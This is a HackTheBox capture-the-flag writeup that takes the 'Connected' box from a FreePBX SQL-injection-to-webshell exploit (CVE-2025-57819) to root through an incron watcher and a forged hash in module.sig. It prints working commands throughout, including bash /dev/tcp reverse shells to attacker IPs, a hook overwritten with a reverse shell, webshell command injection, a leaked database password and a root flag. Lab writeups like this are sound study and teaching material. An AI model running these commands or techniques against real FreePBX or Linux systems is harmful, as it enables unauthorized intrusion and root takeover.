# HackTheBox — Connected — Full Writeup (User → Root)

**OS:** Linux (CentOS 7)
**Difficulty:** Medium
**Season:** HTB Season 11
**Stack:** FreePBX 16.0.40.7, Apache 2.4.6, PHP 7.4.16, OpenSSH 7.4
**Chain:** CVE-2025-57819 (unauth SQLi → RCE) → reverse shell as `asterisk` → incron + `module.sig` signature-bypass → root

> This writeup includes the **dead ends** as well as the working path, because the wrong turns are where most of the learning is. Search for the "DEAD END" markers to see what *didn't* work and why.

---

## Table of Contents
1. Connectivity & Recon
2. Initial Access (CVE-2025-57819)
3. Foothold & User Flag
4. Privilege Escalation Enumeration
5. Dead Ends (and why they failed)
6. The Working Root Exploit (incron + module.sig)
7. Flags
8. Lessons Learned

---

## 1. Connectivity & Recon

### Initial nmap — everything filtered

```bash
nmap -p- --min-rate 5000 10.129.5.255 -Pn
```
```
All 65535 scanned ports ... are in ignored states.
Not shown: 65520 filtered tcp ports (no-response), 15 filtered tcp ports (host-unreach)
```

`host-unreach` in the results is the tell — packets weren't being dropped at the target, they were being rejected by the gateway. UDP was also blank:

```bash
sudo nmap -sU --top-ports 100 10.129.5.255 -Pn
# All 100 ... open|filtered
```

### Diagnosing the routing

```bash
ip a show tun0          # tunnel up, inet 10.10.x.x
ip route show           # 10.129.0.0/16 via 10.10.16.1 dev tun0  (route present)
ping -c 3 10.10.10.2    # gateway reachable
traceroute -n 10.129.5.255
# hop 6: 10.10.16.1 ... !H   <- Host Unreachable from the gateway
```

The `!H` meant the machine itself was unreachable at that moment — a machine reset / fresh spawn fixed it. **The IP changes on every respawn** (we saw `10.129.5.255`, `.7.237`, `.10.36`, `.24.100` across the session), so `/etc/hosts` has to be updated each time.

> **Note on timeouts later in the box:** intermittent connection timeouts during web exploitation can be an **MTU mismatch** between the VPN tunnel and the target, not the app blocking you. Fix:
> ```bash
> sudo ip link set dev tun0 mtu 1200
> ```

### Hostname resolution

The server 301-redirects everything to `connected.htb`, so add it to hosts:

```bash
echo "10.129.x.x connected.htb" | sudo tee -a /etc/hosts
```

A `curl -v` to a path showed the redirect target clearly:
```
< HTTP/1.1 301 Moved Permanently
< Location: http://connected.htb/...
< Server: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
```

Logging into `/admin/config.php` confirmed the version in the page footer: **FreePBX 16.0.40.7**.

---

## 2. Initial Access — CVE-2025-57819

**CVE-2025-57819** is an unauthenticated SQL injection in the FreePBX Endpoint Manager (`/admin/ajax.php`) that allows RCE. The public watchTowr PoC injects a malicious cron job into the `cron_jobs` table; the cron writes a PHP webshell into the webroot, which becomes reachable after ~1–2 minutes.

### DEAD END #1 — DNS resolution failure

First run failed because the script's target hostname wasn't resolvable:

```
socket.gaierror: [Errno -2] Name or service not known
... Failed to resolve 'freepbx.lab.local'
```

**Fix:** point the script at the real, hosts-mapped name (`http://connected.htb`), not a placeholder.

### Successful exploitation

```bash
python3 watchTowr-vs-FreePBX-CVE-2025-57819.py -H http://connected.htb
```
```
[+] Sending exploit request
[+] Waiting 2 minutes for DAG script to be created
[+] VULNERABLE - webshell found: http://connected.htb/this-is-an-ioc-not-actually-watchTowr-<id>.php?cmd=hostname
```

**The webshell `<id>` is randomized on every run** — copy the exact one the script prints (we burned time using a stale ID and 404'd).

### Verify RCE

```bash
curl "http://connected.htb/this-is-an-ioc-not-actually-watchTowr-<id>.php?cmd=id"
# uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

### DEAD END #2 — trying the EDB "authenticated RCE" PHP exploit

We briefly chased EDB-52031 (`/admin/ajax.php?module=api&command=generatedocs`). It needs a **valid authenticated PHPSESSID**:

```
{"error":"ajaxRequest declined - Referrer"}   # wrong Referer header
{"error":"Not Authenticated"}                  # guest session, no privileges
401 {"error":"Not Authenticated"}
```

The session key visible in the login page source was an **unauthenticated** guest session, so it never had the privileges this exploit needs. Abandoned — the watchTowr webshell was already working.

> Side note: `php config.php` failed with `Call to undefined function curl_init()` — the box-side approach needed `php-curl`. We rewrote it in Python instead, but it was a dead end anyway.

---

## 3. Foothold & User Flag

### Reverse shell via the webshell

```bash
# Terminal 1 (Kali)
nc -lvnp 4444

# Terminal 2 — trigger callback (use YOUR current tun0 IP)
curl "http://connected.htb/this-is-an-ioc-not-actually-watchTowr-<id>.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/10.10.16.192/4444+0>%261'"
```

Caught a shell as `asterisk`.

### TTY upgrade

`Ctrl+Z` didn't behave in this environment, so the reliable upgrade was:
```bash
script /dev/null -c bash
export TERM=xterm
```

### User flag

```bash
find / -name "user.txt" 2>/dev/null
# /home/asterisk/user.txt
cat /home/asterisk/user.txt
```

---

## 4. Privilege Escalation Enumeration

### Situational awareness
```bash
id                                   # asterisk, uid 999
uname -a                             # 3.10.0-1160.el7.x86_64 (CentOS 7)
cat /etc/passwd | grep -v nologin    # root, asterisk, _laurel
```

### sudo (needs a TTY)
```bash
sudo -l
# "sudo: no tty present and no askpass program specified"  -> needs the script /dev/null trick
# after TTY upgrade: prompted for password we don't have -> not viable
```

### SUID / capabilities / cron
```bash
find / -perm -4000 2>/dev/null
# notable: pkexec, incrontab (both SUID root), plus standard set

getcap -r / 2>/dev/null
# nothing that grants setuid to a scripting interpreter

cat /etc/crontab
ls /etc/cron.d/            # 0hourly, cron-updates, raid-check, sysstat
cat /var/spool/cron/root   # empty / not readable
```

### Credentials in config
```bash
cat /etc/freepbx.conf
# AMPDBUSER = freepbxuser
# AMPDBPASS = mZzDpAGKTmPJ
# AMPDBHOST = localhost / AMPDBNAME = asterisk

cat /home/asterisk/.bash_history
# su root      <- someone tried it; the DB pass does NOT work for root
```

### Interesting root processes
```bash
ps aux | grep root
# root ... /usr/bin/python3.6 -m aiohttp.web aiovega.web:app_factory -H 127.0.0.1 -P 4000
# root ... /usr/sbin/incrond                     <- the eventual privesc engine
# root ... /bin/sh /usr/sbin/safe_asterisk
```

### LinPEAS
```bash
# Kali
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh
python3 -m http.server 8080
# Target
curl http://10.10.16.192:8080/linpeas.sh -o /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh | tee /tmp/out.txt
```
Key hits: `asterisk`-group-writable files under `/etc/asterisk` and `/etc/amportal.conf`, a root-owned `dialplan-exec` binary, and the incron config.

### The incron config (the real lead)
```bash
cat /etc/incron.d/*
```
```
/var/spool/asterisk/sysadmin/vpnget            IN_CLOSE_WRITE /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/update_system_cron IN_CLOSE_WRITE /usr/sbin/sysadmin_update_set_cron
/var/spool/asterisk/sysadmin/portmgmt_setup    IN_CLOSE_WRITE /usr/sbin/sysadmin_portmgmt
... (more sysadmin triggers) ...
/usr/local/asterisk/incron      IN_CLOSE_WRITE                /usr/bin/sysadmin_manager --local $#
/var/spool/asterisk/incron      IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

`incrond` runs as **root**. Writing into a watched directory makes root execute `sysadmin_manager` with the filename as an argument.

### Reading the dispatcher (plaintext, not ioncube)
```bash
cat /usr/bin/sysadmin_manager
```
Crucial logic (paraphrased from the source):
- Filename format `module_hook` or `module.hook.params`.
- For a normal module: `$sigfile = .../modules/$module/module.sig`, `$hookfile = .../modules/$module/hooks/$hook`.
- Verifies the `.sig`'s GPG signature and that it was `signedwith` a **whitelisted key**.
- Then checks `hash_file('sha256', $hookfile)` **matches the hash recorded inside `module.sig`**.
- Sanitizes params, checks `is_executable`, then `system("$hookfile $params")` **as root**.

The hashes-inside-the-sig check is the crux: it's an integrity check where **the defender's hash database lives in a file the attacker can write**.

---

## 5. Dead Ends (and why they failed)

These ate the most time. Documented so you recognize and skip them faster next time.

### DEAD END #3 — PwnKit (CVE-2021-4034)
`polkit-0.112` is in the vulnerable range, so this looked perfect.
```bash
rpm -qa | grep polkit            # polkit-0.112-26.el7_9.1
curl http://10.10.16.192:8080/PwnKit -o PwnKit; chmod +x PwnKit; ./PwnKit
# "Failed to copy file: File exists" / silently no shell
./PwnKit32
# bad ELF interpreter: /lib64/ld-linux.so.2 (32-bit loader missing)
```
Never escalated. The intended path wasn't a kernel/polkit exploit — chasing the "obvious" CVE was a detour. **Lesson: a matching version number is not a working exploit.**

### DEAD END #4 — `su root` with the DB password
```bash
su root      # password: mZzDpAGKTmPJ  -> Authentication failure
```
Config passwords aren't always reused for root. Quick to test, fine to try, but it wasn't the path.

### DEAD END #5 — PATH hijack on `which amportal`
`sysadmin_amportal_restart` (triggered by the `amportal_restart` incron file) runs:
```sh
export PATH=$PATH:/usr/local/sbin/:/usr/local/bin/
`which amportal` restart
```
`amportal` doesn't exist, so the idea was to plant a malicious `amportal` in a PATH dir. But:
```bash
ls -ld /usr/local/sbin /usr/local/bin /usr/sbin /usr/bin   # all root-owned, NOT writable
```
Nothing in PATH was writable, so we couldn't plant the binary. Dead end.

### DEAD END #6 — creating the missing `sysadmin_portmgmt`
The `portmgmt_setup` incron rule points at `/usr/sbin/sysadmin_portmgmt`, which doesn't exist. Idea: create it.
```bash
touch /usr/sbin/sysadmin_portmgmt   # Permission denied  (/usr/sbin not writable)
```
Dead end.

### DEAD END #7 — sourced files (`/etc/rc.d/init.d/functions`)
A hint said "root sources a writable file." The sysadmin restart scripts do `. /etc/rc.d/init.d/functions`:
```bash
echo test >> /etc/rc.d/init.d/functions   # Permission denied  (root-owned)
```
Not writable. Dead end.

### DEAD END #8 — `/etc/amportal.conf` injection
It *is* writable by the asterisk group:
```bash
ls -la /etc/amportal.conf            # -rw-rw---- asterisk asterisk
echo test >> /etc/amportal.conf; echo $?   # 0  (writable)
```
But `sysadmin_update_set_cron` only **reads** it with `file()` + `explode('=', ...)` — it parses key=value, it does **not** source or execute it. No code execution. Dead end.

### DEAD END #9 — the `aiovega` service on :4000
Root-owned aiohttp app on localhost. Looked juicy.
```bash
curl http://127.0.0.1:4000/      # {"status":400,"message":"Vega to proxy to isn't specified"}
ls /usr/lib/python3.6/site-packages/aiovega/   # config.py, shell.py, web/, ...
```
It's a config proxy for a physical Vega VoIP device. With no device to talk to, there was no reachable code-exec path from our position. Interesting rabbit hole, not the route.

### DEAD END #10 — ioncube-encrypted hooks
The juicy-looking hooks (`update-timezone`, `vega-bridge-hook`, `freepbx_installer`, `includes.php`) are all **ionCube-encrypted** PHP — opaque blobs. Can't read or trivially tamper. The GPG-verification logic we needed was instead in the **plaintext** `sysadmin_manager`.

### THE PROOF-OF-CONCEPT THAT REDIRECTED EVERYTHING
After all the guessing, one five-second test confirmed the real mechanism:
```bash
echo test > /usr/local/asterisk/incron/SYSTEM.test
sleep 3
ls -la /usr/local/asterisk/incron/
# directory empty again -> root (sysadmin_manager) consumed & deleted the file
```
**This is the single most useful command in the whole box.** It *proved* a root process acts on a directory we can write to. Everything before this was theory; this was evidence. Test the trigger before theorizing the exploit.

---

## 6. The Working Root Exploit — incron + module.sig signature bypass

### The idea
`sysadmin_manager` trusts the SHA-256 hashes stored **inside `module.sig`** to detect hook tampering. But for many modules, **both** the hook file **and** `module.sig` are writable by `asterisk`. So:

1. Overwrite a legitimate hook with a reverse shell.
2. Recompute its SHA-256.
3. Rewrite the hash entry inside `module.sig` to match.
4. Drop a file into the incron-watched dir to make root run the hook.

The GPG signature on the `.sig` wrapper still validates (you're not touching the signature itself / it's a legitimately signed module), and the hash comparison passes because you control both sides.

### Confirm a writable hook + its sig
```bash
find /var/www/html/admin/modules/*/hooks/ -writable 2>/dev/null
# ... /ucp/hooks/logrotate  (writable, asterisk-owned)
ls -la /var/www/html/admin/modules/ucp/module.sig   # asterisk-owned, writable
```

### Step 1 — back up and overwrite the hook
```bash
cp /var/www/html/admin/modules/ucp/hooks/logrotate \
   /var/www/html/admin/modules/ucp/hooks/logrotate.bak

cat > /var/www/html/admin/modules/ucp/hooks/logrotate << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/10.10.17.113/4445 0>&1
EOF

chmod +x /var/www/html/admin/modules/ucp/hooks/logrotate   # is_executable() is checked
```

### Step 2 — recompute the hash
```bash
NEW_HASH=$(sha256sum /var/www/html/admin/modules/ucp/hooks/logrotate | awk '{print $1}')
echo "$NEW_HASH"
# 8fb9a8635ce604875a5a870706e89125540568b68a7237631597eac6233b6aec
```

### Step 3 — patch module.sig

> **GOTCHA WE HIT:** the first attempt used `$8fb9a8...` — a literal `$` in front of the hash. Bash expanded `$8` as a positional parameter (empty), corrupting the substitution. **Use the variable name, not `$<literal-hash>`.**

```bash
# WRONG (what tripped us up):
# sed -i "s#hooks/logrotate = .*#hooks/logrotate = $8fb9a8...#" .../module.sig

# RIGHT:
sed -i "s#hooks/logrotate = .*#hooks/logrotate = $NEW_HASH#" \
   /var/www/html/admin/modules/ucp/module.sig

# ALWAYS verify the line actually got the real hash:
grep "hooks/logrotate" /var/www/html/admin/modules/ucp/module.sig
```
If the `grep` shows your hash, the integrity check will pass. If the file uses a different delimiter/format, inspect it first (`cat .../module.sig | grep -i logrotate`) and adjust the `sed` pattern.

### Step 4 — trigger incron
```bash
# Kali listener for the ROOT shell
nc -lvnp 4445

# On target — filename is module.hookname
touch /var/spool/asterisk/incron/ucp.logrotate
```

incron fires → root runs `sysadmin_manager ucp.logrotate` → verifies sig + matching hash → `system()` runs your hook → **root reverse shell on 4445**.

---

## 7. Flags
```bash
# user
cat /home/asterisk/user.txt

# root (after catching the 4445 shell)
id            # uid=0(root)
cat /root/root.txt
# 600e534af8f4d69c70a0291707a445ad
```

---

## 8. Lessons Learned

1. **Test the trigger before theorizing the exploit.** The `echo test > /usr/local/asterisk/incron/SYSTEM.test` → file-deleted check proved the mechanism in 5 seconds and would have saved the PwnKit / PATH-hijack / portmgmt / functions / amportal.conf detours.

2. **A matching version number ≠ a working exploit.** polkit 0.112 *looked* like guaranteed PwnKit; it never escalated. Don't anchor on the obvious CVE.

3. **Integrity checks are only as trustworthy as the location of the hash database.** When an app verifies a file against a hash stored in *another writable file*, controlling both defeats the check entirely. This is the heart of this box.

4. **incron / inotify watchers running as root over user-writable paths are a privesc class.** Any directory a root file-watcher monitors that you can write to is an execution primitive — go read what the handler does.

5. **Operational gotchas that cost real time:**
   - HTB IPs change on respawn — update `/etc/hosts` every time; the watchTowr webshell `<id>` is randomized per run.
   - Connection timeouts during web exploit can be **MTU** (`sudo ip link set dev tun0 mtu 1200`), not the app.
   - `script /dev/null -c bash` is a reliable TTY upgrade when `Ctrl+Z`/`stty` is awkward.
   - In bash, `$NAME` expands a variable; `$<literal>` tries to expand the literal as a variable. The errant `$` in front of the hash silently corrupted the `sed`.

---

*For educational use on a machine you're authorized to test (HTB lab).* 
